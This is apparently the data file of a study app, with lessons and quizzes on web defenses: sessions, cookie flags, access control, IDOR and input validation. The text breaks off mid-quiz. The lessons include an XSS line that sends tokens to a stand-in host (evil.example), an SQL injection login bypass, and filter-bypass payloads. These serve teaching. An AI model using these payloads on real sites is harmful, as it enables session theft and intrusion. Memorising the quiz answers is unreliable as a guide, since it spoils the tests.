/* Chapter 5: Core Defense Mechanisms
   Source: Topic 5 slides (PSUT 13434), based on The Web Application Hacker's Handbook
   (Stuttard and Pinto, 2011), chapters 2, 7 and 8.
   Question format: o[0] is always the correct option (the app shuffles it into the exam format). */
window.COURSE = window.COURSE || { chapters: [], cards: [], mock: [] };
window.COURSE.chapters.push({
  id: 'ch5',
  n: 5,
  label: 'Chapter 5',
  short: 'Chapter 5',
  title: 'Core Defense Mechanisms',
  lessons: [
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l1',
      t: 'The Four Core Defense Mechanisms',
      src: 'Slides 3-9',
      body: `
<p>Web applications face one <b>fundamental security problem</b>:</p>
<blockquote><b>All user input is untrusted.</b></blockquote>
<p>To defend against attacks, applications use four core mechanisms:</p>
<div class="tbl"><table>
<tr><th>Mechanism</th><th>Goal on the slide</th></tr>
<tr><td><b>Handling user access</b></td><td>Prevent <b>unauthorized access</b> to the application's data and functionality</td></tr>
<tr><td><b>Handling user input</b></td><td>Prevent <b>malformed input</b> from causing undesirable behavior</td></tr>
<tr><td><b>Handling attackers</b></td><td>Respond appropriately when targeted, using <b>defensive and sometimes offensive</b> measures</td></tr>
<tr><td><b>Application management</b></td><td>Let administrators <b>monitor activities and configure</b> functionality</td></tr>
</table></div>
<p>These mechanisms form <b>the majority of an application's attack surface</b>. So understanding how they work, and where they break, is essential for testing and securing web applications.</p>
<div class="trap"><b>The defenses are also the target.</b> The login page, the session cookie, the input filter, the admin panel: they exist to protect, but attackers go straight for them, because breaking one of them breaks everything behind it.</div>

<h4>Three warm-up scenarios from the slides</h4>
<div class="tbl"><table>
<tr><th>Scenario</th><th>Flaw</th><th>Fix on the slide</th></tr>
<tr><td>A regular user types <code>/admin-panel</code> in the URL and the admin page opens</td><td>Lack of proper <b>authorization checks</b>: OWASP <b>A01:2021 Broken Access Control</b></td><td>Role-Based Access Control (RBAC) · <b>server-side</b> authorization, not hidden front-end links</td></tr>
<tr><td>No account lockout; a script tries many passwords for one account</td><td><b>Brute force</b> attack</td><td>Account lockout after a few failures · CAPTCHA after repeated failures · MFA</td></tr>
<tr><td><code>GET /api/user-details?userId=123</code>; the attacker changes it to 456 and sees another user's data</td><td><b>IDOR</b> (Insecure Direct Object Reference)</td><td>Proper authentication · server-side access checks for each object · avoid predictable IDs (use <b>UUIDs/GUIDs</b>, 128-bit)</td></tr>
</table></div>
<div class="trap"><b>Hiding a link is not access control.</b> Removing the "Admin" button from the menu does nothing if the server still serves <code>/admin-panel</code> to anyone who asks. The check must be on the server.</div>`,
      quiz: [
        { id: 'c5l1q1', l: 'c5l1', q: 'What is the fundamental security problem of web applications according to the slides?',
          o: [['All user input is untrusted', 'Correct.'], ['HTTP is too slow for secure communication', 'Not the slide\'s statement.'], ['Users forget their passwords', 'Not the fundamental problem.'], ['Databases cannot be encrypted', 'Not true.']],
          k: 'Untrusted input.' },
        { id: 'c5l1q2', l: 'c5l1', q: 'Which core mechanism allows administrators to monitor activities and configure functionality?',
          o: [['Application management', 'Correct.'], ['Handling user access', 'Prevents unauthorized access.'], ['Handling user input', 'Prevents malformed input problems.'], ['Handling attackers', 'Responds to attacks.']],
          k: 'Admin functions.' },
        { id: 'c5l1q3', l: 'c5l1', q: 'Why does the slide say understanding the core defense mechanisms is essential for testing an application?',
          o: [['They form the majority of the application\'s attack surface', 'Correct.'], ['They are the cheapest part to build', 'Not the reason.'], ['They never contain vulnerabilities', 'They often do.'], ['They run only on the client side', 'Not true.']],
          k: 'Defenses = most of the attack surface.' },
        { id: 'c5l1q4', l: 'c5l1', q: 'A regular user reaches the admin page just by typing /admin-panel. Which fix does the slide recommend?',
          o: [['Server-side authorization with Role-Based Access Control', 'Correct.'], ['Hiding the admin link in the front end', 'The slide says not to rely on hidden front-end links.'], ['Renaming the page to a long random URL only', 'Still no authorization check.'], ['Adding a CAPTCHA to the admin page', 'CAPTCHA fights bots, not authorization.']],
          k: 'Check on the server, by role.' },
        { id: 'c5l1q5', l: 'c5l1', q: 'Which mechanism can respond to attackers with "defensive and sometimes offensive measures"?',
          o: [['Handling attackers', 'Correct.'], ['Handling user input', 'About input.'], ['Application management', 'About admin functions.'], ['Handling user access', 'About authentication, sessions and access control.']],
          k: 'Handling attackers.' },
        { id: 'c5l1q6', l: 'c5l1', q: 'Why do the slides recommend UUIDs or GUIDs instead of IDs like 123?',
          o: [['They are not predictable, so attackers cannot simply guess the next ID', 'Correct. Still combine with server-side access checks.'], ['They make the database faster', 'Not the reason.'], ['They encrypt the record automatically', 'They do not encrypt.'], ['They remove the need for authentication', 'Authentication is still required.']],
          k: 'Unpredictable IDs.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l2',
      t: 'Handling User Access and Authentication',
      src: 'Slides 10-13',
      body: `
<p>Applications have different <b>categories of users</b>: <b>anonymous</b>, <b>authenticated</b>, and <b>administrative</b>. Each may access different data. Example: a webmail user should read their own email, not others'.</p>
<p>Access is handled by <b>three interrelated mechanisms</b>:</p>
<figure class="dg"><div class="flow wrap"><div class="bx hi">Authentication<br><small>Who are you?</small></div><div class="ar">→</div><div class="bx hi">Session management<br><small>Remember who you are</small></div><div class="ar">→</div><div class="bx hi">Access control<br><small>Are you allowed to do this?</small></div></div><figcaption>The three mechanisms depend on each other: access control trusts the session, which trusts the login.</figcaption></figure>
<ul>
<li>Each mechanism is a significant part of the attack surface and fundamental to security.</li>
<li>The security is <b>only as strong as the weakest link</b>: a defect in any one may give attackers <b>unrestricted access</b> to functionality and data.</li>
</ul>
<div class="ex"><b>Weakest link.</b> A bank has strong passwords and MFA (authentication), and careful role checks (access control). But its session IDs are sequential: 1001, 1002, 1003. An attacker skips the login completely by guessing someone else's session ID. One weak mechanism undid the other two.</div>

<h4>Authentication</h4>
<ul>
<li>Controls user access by <b>verifying identities</b>. Most apps use username and password.</li>
<li><b>Security-critical</b> apps may add extra credentials and <b>multistage</b> login.</li>
<li><b>Supporting functions</b>: registration, account recovery, forgot password, password change.</li>
<li><b>Common defects</b> in design or implementation: <b>exposing usernames</b>, password <b>brute forcing</b>, <b>bypassing</b> login functions.</li>
<li>Authentication is a <b>prime target</b> for attackers because of its significance.</li>
</ul>
<div class="trap"><b>Supporting functions are part of authentication.</b> A strong login page is useless if "forgot password" lets anyone reset any account. Exam options that list registration, recovery, or password change as "not related to authentication" are wrong.</div>`,
      quiz: [
        { id: 'c5l2q1', l: 'c5l2', q: 'Which three interrelated mechanisms do web applications use to handle user access?',
          o: [['Authentication, session management, access control', 'Correct.'], ['Confidentiality, integrity, availability', 'CIA triad.'], ['Blacklisting, whitelisting, sanitization', 'Input handling approaches.'], ['Logging, alerting, reacting', 'Handling attackers.']],
          k: 'Auth → session → access control.' },
        { id: 'c5l2q2', l: 'c5l2', q: '"The security provided by these mechanisms is only as strong as..."',
          o: [['...the weakest link', 'Correct. A defect in any component may give unrestricted access.'], ['...the strongest password', 'Not the slide.'], ['...the firewall', 'Not the slide.'], ['...the number of users', 'Not the slide.']],
          k: 'Weakest link.' },
        { id: 'c5l2q3', l: 'c5l2', q: 'Which of the following is a supporting function of authentication?',
          o: [['Forgot password / account recovery', 'Correct.'], ['Directory listing', 'A server configuration.'], ['Rate limiting the API', 'Handling attackers.'], ['HTML encoding output', 'Input handling.']],
          k: 'Registration, recovery, forgot/change password.' },
        { id: 'c5l2q4', l: 'c5l2', q: 'Which of the following is listed as a common authentication defect?',
          o: [['Exposing usernames', 'Correct, with brute forcing and bypassing login.'], ['Too many CPU cores', 'Not a defect.'], ['Using HTTPS', 'A good practice.'], ['Using UUIDs', 'A good practice.']],
          k: 'Exposing usernames, brute force, bypass.' },
        { id: 'c5l2q5', l: 'c5l2', q: 'Which three user categories does the slide name?',
          o: [['Anonymous, authenticated, administrative', 'Correct.'], ['Guest, premium, enterprise', 'Business tiers, not on the slide.'], ['Subject, object, rule', 'Access control components.'], ['White hat, black hat, grey hat', 'Attacker types.']],
          k: 'Anonymous / authenticated / admin.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l3',
      t: 'Session Management and Its Vulnerabilities',
      src: 'Slides 14-22',
      body: `
<p><b>HTTP is stateless</b>: each request from the browser is independent and does not remember earlier ones. So applications use <b>sessions</b> to keep user state.</p>
<div class="cycle">
<div class="ph"><b>Session creation</b><span>After login, the app creates a unique session (token) for the user</span></div>
<div class="ph"><b>Session transmission</b><span>The token is sent with every HTTP request, so the app knows who is asking</span></div>
<div class="ph"><b>Common method</b><span>HTTP cookies are the standard way to carry session tokens</span></div>
<div class="ph"><b>Expiry / invalidation</b><span>Expires after inactivity; killed on logout and on password change</span></div>
</div>

<h4>Six session vulnerabilities</h4>
<div class="tbl"><table>
<tr><th>Vulnerability</th><th>What goes wrong</th></tr>
<tr><td><b>Predictable session IDs</b></td><td>Tokens must be <b>random, unpredictable, and unique</b>. Sequential/time-based (<code>SID=1001, 1002, 1003</code>) or meaningful tokens (<code>token=admin-20250418-001</code>, containing usernames or timestamps) can be guessed. Risks: hijacking, information leakage, token forgery. Detection: <b>Burp Suite Sequencer</b> analyzes token randomness</td></tr>
<tr><td><b>Session fixation</b></td><td>The attacker <b>sets the session ID before login</b>, sends the victim a link with it, the victim logs in, and the attacker reuses the same ID. You don't steal the token: you <b>give it</b> to the victim</td></tr>
<tr><td><b>Session hijacking</b></td><td>The attacker <b>steals</b> a valid token: via <b>XSS</b> (<code>document.cookie</code>), <b>sniffing</b> HTTP traffic, or <b>social engineering</b>. "Once I have your session ID, I am you", until it expires or is killed</td></tr>
<tr><td><b>Insecure token storage</b></td><td>Tokens in <b>localStorage/sessionStorage</b> (readable by JavaScript) or plaintext cookies/files are open to XSS or malware. Best practice: <b>HttpOnly cookies</b></td></tr>
<tr><td><b>Lack of session timeout</b></td><td>Sessions that never end become <b>persistent backdoors</b>: logout doesn't invalidate the token; no timeout; sensitive events (password reset, email change, role downgrade, account deactivation, re-login from another device) don't kill sessions</td></tr>
<tr><td><b>Weak session ID regeneration</b></td><td>The <b>same ID before and after login</b>, or across privilege levels. Allows <b>fixation</b> and <b>privilege escalation</b>. Fix: <b>regenerate the ID after login and privilege changes</b></td></tr>
</table></div>
<div class="two">
<div class="card"><h5>Fixation</h5><p>Attacker → <b>gives</b> a known ID to the victim <b>before</b> login → victim logs in with it → attacker uses it.</p></div>
<div class="card"><h5>Hijacking</h5><p>Victim logs in normally → attacker <b>steals</b> the ID <b>after</b> login (XSS, sniffing, social engineering) → attacker uses it.</p></div>
</div>
<div class="trap"><b>Fixation and regeneration go together.</b> Session fixation only works if the app keeps the same session ID after login. Regenerating the ID at login is the direct fix.</div>
<div class="ex"><b>Insecure storage + XSS.</b> A single-page app saves its token in <code>localStorage</code>. A comment field has an XSS bug: <code>&lt;script&gt;fetch('https://evil.example/?t='+localStorage.token)&lt;/script&gt;</code>. Every user who views the comment sends their token to the attacker. With an HttpOnly cookie, the script could not read the token.</div>`,
      quiz: [
        { id: 'c5l3q1', l: 'c5l3', q: 'Why do web applications need session management?',
          o: [['HTTP is stateless, so each request is independent and does not remember earlier interactions', 'Correct.'], ['HTTP encrypts every request, so the server cannot read the user', 'Not the reason.'], ['Databases cannot store user IDs', 'Not true.'], ['Cookies are required by law', 'Not the reason.']],
          k: 'Stateless HTTP.' },
        { id: 'c5l3q2', l: 'c5l3', q: 'An attacker sends a victim a link containing a session ID the attacker chose. The victim logs in, and the attacker then uses that same ID. What attack is this?',
          o: [['Session fixation', 'Correct. The attacker gives the token instead of stealing it.'], ['Session hijacking', 'Hijacking steals an existing token.'], ['Predictable session IDs', 'The ID was chosen, not guessed.'], ['IDOR', 'Not about object references.']],
          k: 'Give the token before login → fixation.' },
        { id: 'c5l3q3', l: 'c5l3', q: 'Which tool does the slide name for analyzing the randomness of session tokens?',
          o: [['Burp Suite Sequencer', 'Correct.'], ['Nmap', 'Port scanner.'], ['Wireshark', 'Packet sniffer.'], ['AppVerifier', 'Runtime analysis (Chapter 3).']],
          k: 'Sequencer.' },
        { id: 'c5l3q4', l: 'c5l3', q: 'A site issues tokens like token=admin-20250418-001. What is wrong with this?',
          o: [['The token has internal meaning (username, date, counter), so it can be predicted or forged', 'Correct.'], ['It is too long to send in a cookie', 'Length is not the issue.'], ['It is not stored in localStorage', 'localStorage would be worse.'], ['Nothing; it is unique', 'Unique but predictable.']],
          k: 'Meaningful token → predictable.' },
        { id: 'c5l3q5', l: 'c5l3', q: 'Which method of session hijacking is listed on the slide?',
          o: [['XSS reading document.cookie', 'Correct, along with sniffing and social engineering.'], ['Account lockout', 'A defense.'], ['Parameterized queries', 'A defense against SQL injection.'], ['Using UUIDs', 'A defense against guessing.']],
          k: 'XSS, sniffing, social engineering.' },
        { id: 'c5l3q6', l: 'c5l3', q: 'A user changes their password because they suspect their account was compromised, but the attacker\'s session stays active. Which vulnerability is this?',
          o: [['Lack of session timeout / weak termination: sensitive events do not kill sessions', 'Correct.'], ['Session fixation', 'Fixation is about setting the ID before login.'], ['Predictable session IDs', 'Not about guessing.'], ['Insecure token storage', 'Not about where the token is stored.']],
          k: 'Password change must kill sessions.' },
        { id: 'c5l3q7', l: 'c5l3', q: 'The same session ID is used before and after login. Which TWO problems does the slide say this allows?',
          o: [['Fixation attacks and privilege escalation', 'Correct.'], ['DDoS and ransomware', 'Not session issues.'], ['SQL injection and XSS', 'Input problems.'], ['Sniffing and spoofing', 'Network attacks.']],
          k: 'No regeneration → fixation + escalation.' },
        { id: 'c5l3q8', l: 'c5l3', q: 'Where does the slide recommend storing session tokens?',
          o: [['In HttpOnly cookies', 'Correct. JavaScript cannot read them.'], ['In localStorage', 'Readable by JavaScript, so XSS can steal it.'], ['In sessionStorage', 'Also readable by JavaScript.'], ['In the URL query string', 'Leaks in logs and links.']],
          k: 'HttpOnly cookie.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l4',
      t: 'Protecting Sessions Throughout Their Life Cycle',
      src: 'Slides 23, 43',
      body: `
<p>The slide's checklist for protecting a session from creation to destruction:</p>
<h4>1. Cookie flags</h4>
<div class="tbl"><table>
<tr><th>Flag</th><th>Effect</th><th>Stops</th></tr>
<tr><td><b>Secure</b></td><td>Cookie is sent <b>only over HTTPS</b></td><td>Sniffing / MitM on plain HTTP</td></tr>
<tr><td><b>HttpOnly</b></td><td>Cookie is <b>inaccessible to JavaScript</b></td><td>XSS stealing <code>document.cookie</code></td></tr>
<tr><td><b>SameSite=Strict or Lax</b></td><td><b>Limits cross-site</b> sending: controls whether the cookie is sent when navigating from another website</td><td>Cross-site attacks such as CSRF</td></tr>
</table></div>
<p>The slide's secure example: <code>Set-Cookie: session_id=abc123; HttpOnly; Secure; SameSite=Strict</code></p>
<h4>2. Enforce HTTPS site-wide</h4>
<h4>3. Regenerate the session ID</h4>
<p>After <b>login</b>, <b>privilege changes</b>, or <b>re-authentication</b>.</p>
<h4>4. Set timeouts</h4>
<div class="two">
<div class="card"><h5>Idle / inactivity timeout</h5><p>E.g. <b>15-30 minutes</b> without activity.</p></div>
<div class="card"><h5>Absolute session lifespan</h5><p>E.g. <b>6-12 hours</b> total, even if the user stays active.</p></div>
</div>
<h4>5. Invalidate sessions on</h4>
<p>Logout · Password reset · Account updates · Concurrent login</p>
<div class="ex"><b>Scenario from the slides.</b> An app stores the session token in a cookie <b>without HttpOnly and Secure</b>. Risk: the cookie can be stolen with <b>XSS</b> (no HttpOnly) or by a <b>man-in-the-middle</b> on HTTP (no Secure). Fix: add <code>HttpOnly; Secure; SameSite=Strict</code>.</div>
<div class="trap"><b>Which flag for which attack?</b> XSS → HttpOnly. Sniffing / MitM → Secure (and HTTPS). Cross-site requests → SameSite. Exams love to swap these.</div>`,
      quiz: [
        { id: 'c5l4q1', l: 'c5l4', q: 'Which cookie flag prevents JavaScript from reading the session cookie?',
          o: [['HttpOnly', 'Correct.'], ['Secure', 'Sends only over HTTPS.'], ['SameSite', 'Limits cross-site sending.'], ['Expires', 'Sets lifetime.']],
          k: 'HttpOnly → no JS.' },
        { id: 'c5l4q2', l: 'c5l4', q: 'Which cookie flag ensures the cookie is sent only over HTTPS?',
          o: [['Secure', 'Correct.'], ['HttpOnly', 'Blocks JavaScript.'], ['SameSite=Lax', 'Limits cross-site sending.'], ['Domain', 'Sets which hosts receive it.']],
          k: 'Secure → HTTPS only.' },
        { id: 'c5l4q3', l: 'c5l4', q: 'SameSite=Strict controls:',
          o: [['Whether the cookie is sent when navigating from another website', 'Correct.'], ['Whether JavaScript can read the cookie', 'HttpOnly.'], ['Whether the cookie is encrypted', 'Flags do not encrypt.'], ['How long the session lasts', 'Timeouts.']],
          k: 'Cross-site sending.' },
        { id: 'c5l4q4', l: 'c5l4', q: 'Which pair matches the slide\'s example timeouts?',
          o: [['Idle timeout 15-30 minutes; absolute lifespan 6-12 hours', 'Correct.'], ['Idle timeout 6-12 hours; absolute lifespan 15-30 minutes', 'Swapped.'], ['Idle timeout 1 week; no absolute lifespan', 'Too long.'], ['No idle timeout; absolute lifespan 24 hours', 'Not the slide.']],
          k: 'Idle short, absolute longer.' },
        { id: 'c5l4q5', l: 'c5l4', q: 'When should the session ID be regenerated?',
          o: [['After login, privilege changes, or re-authentication', 'Correct.'], ['Only when the server restarts', 'Too rare.'], ['Never; changing it logs the user out', 'Regenerating keeps the user logged in with a new ID.'], ['On every image request', 'Not necessary.']],
          k: 'Login, privilege change, re-auth.' },
        { id: 'c5l4q6', l: 'c5l4', q: 'A cookie is set without HttpOnly and without Secure. How could an attacker exploit this, according to the slide?',
          o: [['Steal the cookie with XSS or a man-in-the-middle attack', 'Correct.'], ['Only with a DDoS attack', 'DDoS does not steal cookies.'], ['Only by guessing the password', 'Not related to the flags.'], ['It cannot be exploited if the password is strong', 'The session is separate from the password.']],
          k: 'No HttpOnly → XSS. No Secure → MitM.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l5',
      t: 'Access Control Models: DAC, MAC, RBAC, ABAC',
      src: 'Slides 24-26',
      body: `
<p><b>Access control</b> is the techniques and mechanisms that govern <b>who or what can access specific resources</b> in a system. It has three key components:</p>
<figure class="dg"><div class="flow wrap"><div class="bx">Subject<br><small>User, device, process</small></div><div class="ar">→ access rule →</div><div class="bx hi">Object<br><small>File, database, network, physical area</small></div></div><figcaption><b>Access rules</b> are the policies and permissions defining what actions subjects can perform on objects (read, write, delete).</figcaption></figure>

<h4>Four access control models</h4>
<div class="tbl"><table>
<tr><th>Model</th><th>Stands for</th><th>Who decides?</th><th>Based on</th><th>Slide example</th></tr>
<tr><td><b>DAC</b></td><td>Discretionary Access Control</td><td>The <b>owner</b> of the resource</td><td>User identity</td><td>You own a file and choose who can read or edit it</td></tr>
<tr><td><b>MAC</b></td><td>Mandatory Access Control</td><td>The <b>system</b>, not the user</td><td>Security <b>labels / levels</b></td><td>Only users with "Top Secret" clearance can access "Top Secret" documents</td></tr>
<tr><td><b>RBAC</b></td><td>Role-Based Access Control</td><td>The user's <b>role</b> in the organization</td><td>Roles (Admin, Manager)</td><td>A doctor can access patient records because their role is "Doctor"</td></tr>
<tr><td><b>ABAC</b></td><td>Attribute-Based Access Control</td><td><b>Many factors</b></td><td>User, resource, and <b>environment</b> attributes</td><td>Access only if the user is in HR, during working hours, from a company laptop</td></tr>
</table></div>
<div class="ex"><b>Everyday examples.</b> Sharing a Google Drive file with a friend: <b>DAC</b> (you own it, you decide). A military document system where even the author cannot share above their clearance: <b>MAC</b>. A hospital app where every "Nurse" sees the same screens: <b>RBAC</b>. A bank allowing large transfers only from a known device in Jordan during the day: <b>ABAC</b>.</div>
<div class="trap"><b>Keyword spotting.</b> "Owner decides" → DAC. "Labels, clearance, system decides" → MAC. "Job role" → RBAC. "Time, location, device, department" (several conditions) → ABAC.</div>`,
      quiz: [
        { id: 'c5l5q1', l: 'c5l5', q: 'In which model does the owner of a resource decide who can access it?',
          o: [['DAC (Discretionary Access Control)', 'Correct.'], ['MAC (Mandatory Access Control)', 'The system decides.'], ['RBAC (Role-Based Access Control)', 'Roles decide.'], ['ABAC (Attribute-Based Access Control)', 'Many attributes decide.']],
          k: 'Owner → DAC.' },
        { id: 'c5l5q2', l: 'c5l5', q: 'A document marked "Top Secret" can only be opened by users with "Top Secret" clearance, and the author cannot change this. Which model is this?',
          o: [['MAC', 'Correct. The system decides using security labels.'], ['DAC', 'In DAC the owner could share it.'], ['RBAC', 'Clearance labels, not job roles.'], ['ABAC', 'A single label, not several attributes.']],
          k: 'Labels + system decides → MAC.' },
        { id: 'c5l5q3', l: 'c5l5', q: 'An HR file can be opened only if the user is in HR, it is during working hours, and the request comes from a company laptop. Which model is this?',
          o: [['ABAC', 'Correct. User, resource and environment attributes.'], ['RBAC', 'Role alone does not include time and device.'], ['MAC', 'Not label-based.'], ['DAC', 'Not owner-decided.']],
          k: 'Several conditions → ABAC.' },
        { id: 'c5l5q4', l: 'c5l5', q: 'In access control, what is a "subject"?',
          o: [['The entity requesting access, such as a user, device, or process', 'Correct.'], ['The resource being protected', 'That is the object.'], ['The policy defining allowed actions', 'That is the access rule.'], ['The audit log of all accesses', 'Not a component on the slide.']],
          k: 'Subject = who asks.' },
        { id: 'c5l5q5', l: 'c5l5', q: 'In a hospital system, all doctors can view patient records because they have the "Doctor" role. Which model is this?',
          o: [['RBAC', 'Correct, the slide\'s example.'], ['DAC', 'Doctors do not own the records.'], ['MAC', 'No security labels.'], ['ABAC', 'Only one factor: the role.']],
          k: 'Role → RBAC.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l6',
      t: 'Broken Access Control: Horizontal, Vertical, IDOR',
      src: 'Slides 27-31',
      body: `
<div class="two">
<div class="card"><h5>Horizontal privilege escalation</h5><p>A normal user accesses resources or actions of <b>other users at the same level</b>.</p><p>Flaws: <b>parameter tampering</b> (<code>user_id=123</code> → <code>124</code>), <b>force browsing</b> to restricted endpoints.</p><p>Test: modify identifiers to reach another user's profile or data.</p></div>
<div class="card"><h5>Vertical privilege escalation</h5><p>A <b>lower-privileged</b> user gains <b>higher-privileged</b> functionality (e.g., admin actions).</p><p>Attackers exploit missing/weak RBAC, <b>tamper with cookies or tokens</b> that contain roles, abuse insecure endpoints like <code>/admin</code> or unprotected <b>PUT/DELETE</b> methods.</p><p>Test: call admin-only APIs while logged in as a basic user.</p></div>
</div>
<div class="ex"><b>Slide example (clinic).</b> Patient may call <code>/appointments</code>, <code>/prescriptions/view</code>. Doctor may call <code>/patients</code>, <code>/prescriptions/edit</code>, <code>/diagnosis</code>. A patient who successfully calls <code>/prescriptions/edit</code> has done <b>vertical</b> escalation. A patient who views another patient's <code>/appointments</code> has done <b>horizontal</b> escalation.</div>

<h4>IDOR (Insecure Direct Object References)</h4>
<p>Popularized by the <b>OWASP 2007 Top Ten</b> (A4). It happens when an app <b>exposes internal object references</b> (user IDs, file names) <b>without proper access checks</b>, so attackers change parameters to reach unauthorized data.</p>
<div class="tbl"><table>
<tr><th>IDOR type</th><th>Example</th></tr>
<tr><td><b>Direct reference to database objects</b></td><td><code>https://insecure-website.com/customer_account?customer_number=132355</code>: the number is used directly as a record index. Changing it shows other customers' records (<b>horizontal</b> escalation). Changing to a privileged user can also give <b>vertical</b> escalation</td></tr>
<tr><td><b>Direct reference to static files</b></td><td>User files stored with sequential or guessable names, or the original upload name, with no access control. Download <code>invoice_1002.pdf</code>, then guess <code>invoice_1003.pdf</code>. Common in reports, documents, image uploads with numeric or timestamp names</td></tr>
</table></div>
<div class="trap"><b>IDOR is a cause; horizontal/vertical are results.</b> IDOR describes <i>how</i> (an exposed reference without a check). Horizontal or vertical escalation describes <i>what you gained</i>. One IDOR can lead to either.</div>`,
      quiz: [
        { id: 'c5l6q1', l: 'c5l6', q: 'A student changes student_id=2021001 to 2021002 in the URL and sees a classmate\'s grades. Which escalation is this?',
          o: [['Horizontal privilege escalation', 'Correct. Same level, another user\'s data.'], ['Vertical privilege escalation', 'The student did not gain admin functions.'], ['Session fixation', 'Not about the session ID.'], ['SSRF', 'The server did not fetch a URL.']],
          k: 'Same level → horizontal.' },
        { id: 'c5l6q2', l: 'c5l6', q: 'A normal user sends a DELETE request to /api/users/7 and the server deletes the account, although only admins should be able to. Which escalation is this?',
          o: [['Vertical privilege escalation', 'Correct. Unprotected DELETE gives higher-privilege functionality.'], ['Horizontal privilege escalation', 'Deleting accounts is an admin function, so it is vertical.'], ['Predictable session IDs', 'Not about sessions.'], ['Spear phishing', 'Not email.']],
          k: 'Admin action → vertical.' },
        { id: 'c5l6q3', l: 'c5l6', q: 'Which OWASP list popularized the term IDOR?',
          o: [['OWASP 2007 Top Ten (A4)', 'Correct.'], ['OWASP 2021 Top Ten (A01)', 'A01:2021 is Broken Access Control, which now includes IDOR.'], ['Microsoft SDL practice 4', 'Not OWASP.'], ['NIST SP 800-64', 'Not OWASP.']],
          k: '2007, A4.' },
        { id: 'c5l6q4', l: 'c5l6', q: 'A user downloads report_2024_0155.pdf, then simply edits the number and downloads report_2024_0156.pdf belonging to someone else. Which IDOR type is this?',
          o: [['IDOR with direct reference to static files', 'Correct.'], ['IDOR with direct reference to database objects', 'This is a file name, not a record index.'], ['Session hijacking', 'No token was stolen.'], ['Vertical privilege escalation only', 'Another user at the same level → horizontal.']],
          k: 'Guessable file names.' },
        { id: 'c5l6q5', l: 'c5l6', q: 'An attacker edits a cookie from role=user to role=admin and gains the admin dashboard. Which technique from the slides is this?',
          o: [['Tampering with cookies or tokens that contain role definitions (vertical escalation)', 'Correct.'], ['Parameter tampering for horizontal escalation', 'Gaining admin is vertical.'], ['Session fixation', 'The session ID was not set by the attacker.'], ['Sniffing', 'Nothing was captured from the network.']],
          k: 'Role in cookie → vertical.' },
        { id: 'c5l6q6', l: 'c5l6', q: 'What is the testing tip for horizontal privilege escalation?',
          o: [['Modify parameters or identifiers to access another user\'s profile or data', 'Correct.'], ['Try admin-only APIs as a basic user', 'That is the vertical tip.'], ['Analyze token randomness with Burp Sequencer', 'Session testing.'], ['Send random data to make the app crash', 'Fuzzing.']],
          k: 'Change IDs → horizontal test.' }
      ]
    },
    /* ------------------------------------------------------------------ */
    {
      id: 'c5l7',
      t: 'Handling User Input: Blacklist, Whitelist, Sanitization',
      src: 'Slides 32-39',
      body: `
<p>Two warm-up scenarios from the slides:</p>
<div class="two">
<div class="card"><h5>SQL injection</h5><p><code>$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";</code></p><p>User input is glued into the query. Typing <code>admin'--</code> as the username comments out the password check.</p></div>
<div class="card"><h5>XSS</h5><p>A contact form's name field receives <code>&lt;script&gt;alert('Hacked!')&lt;/script&gt;</code>.</p><p>Without validation and encoding, the script runs in every browser that displays the name.</p></div>
</div>
<p>Key points about input:</p>
<ul>
<li><b>All user input is untrusted</b>, leading to attacks that cause unintended behavior.</li>
<li>Applications must handle input <b>safely</b> to defend against malicious input.</li>
<li>Input validation is often cited as the defense, but <b>no single protective mechanism can be applied universally</b>. Different inputs need different approaches, sometimes combined.</li>
</ul>

<h4>1. Reject known bad (blacklist)</h4>
<p>Blocks known attack patterns and allows everything else. The <b>least effective</b> approach, because threats evolve and attackers use many encodings. Bypasses on the slide:</p>
<div class="tbl"><table>
<tr><th>Blocked</th><th>Bypass</th><th>Trick</th></tr>
<tr><td><code>SELECT</code></td><td><code>SeLeCt</code></td><td>Change case</td></tr>
<tr><td><code>or 1=1--</code></td><td><code>or 2=2--</code></td><td>Equivalent expression</td></tr>
<tr><td><code>alert('xss')</code></td><td><code>prompt('xss')</code></td><td>Different function</td></tr>
<tr><td>Keyword filters</td><td><code>SELECT/*kjkj*/username,password/*jhvj*/FROM/*fnvhjv*/users</code></td><td>Comments between tokens</td></tr>
<tr><td>Space filters</td><td><code>&lt;img%09onerror=alert(1) src=a&gt;</code></td><td>Tab (<code>%09</code>) instead of space</td></tr>
</table></div>

<h4>2. Accept known good (whitelist)</h4>
<p>Allows <b>only pre-approved</b> patterns or values. <b>Highly effective</b> but impractical for some data, such as names with special characters. Slide example, strict to <code>[a-zA-Z0-9_-]</code>:</p>
<div class="tbl"><table>
<tr><th>Input</th><th>Result</th><th>Why</th></tr>
<tr><td><code>Alice_123</code>, <code>Bob-456</code>, <code>Valid_User99</code></td><td>Valid</td><td>Only allowed characters</td></tr>
<tr><td><code>Eve!@#</code></td><td>Invalid</td><td>Unapproved special characters</td></tr>
<tr><td><code>A</code></td><td>Invalid</td><td>Too short</td></tr>
<tr><td><code>Alaa'_1</code>, <code>José</code></td><td>Invalid</td><td>Apostrophe and accented letter not allowed: real names rejected</td></tr>
</table></div>

<h4>3. Sanitization</h4>
<p><b>Modifies or encodes</b> input to neutralize threats, for example <b>HTML encoding</b> to prevent XSS (<code>&lt;script&gt;</code> becomes <code>&amp;lt;script&amp;gt;</code> and is shown as text). Effective, but <b>complex</b> when dealing with multiple forms of malicious data, and it can be bypassed if the encoding does not match the context.</p>
<div class="trap"><b>Blacklist vs whitelist.</b> Blacklist: "block what I know is bad" (weakest; easy to bypass). Whitelist: "allow only what I know is good" (strong; may reject valid data like <code>O'Brien</code>).</div>`,
      quiz: [
        { id: 'c5l7q1', l: 'c5l7', q: 'Which input handling approach does the slide call the least effective?',
          o: [['Reject known bad (blacklist)', 'Correct.'], ['Accept known good (whitelist)', 'Highly effective.'], ['Safe data handling', 'Most effective when feasible.'], ['Semantic checks', 'Effective against logic attacks.']],
          k: 'Blacklist = weakest.' },
        { id: 'c5l7q2', l: 'c5l7', q: 'A filter blocks the word SELECT. An attacker sends SeLeCt and the attack works. What does this show?',
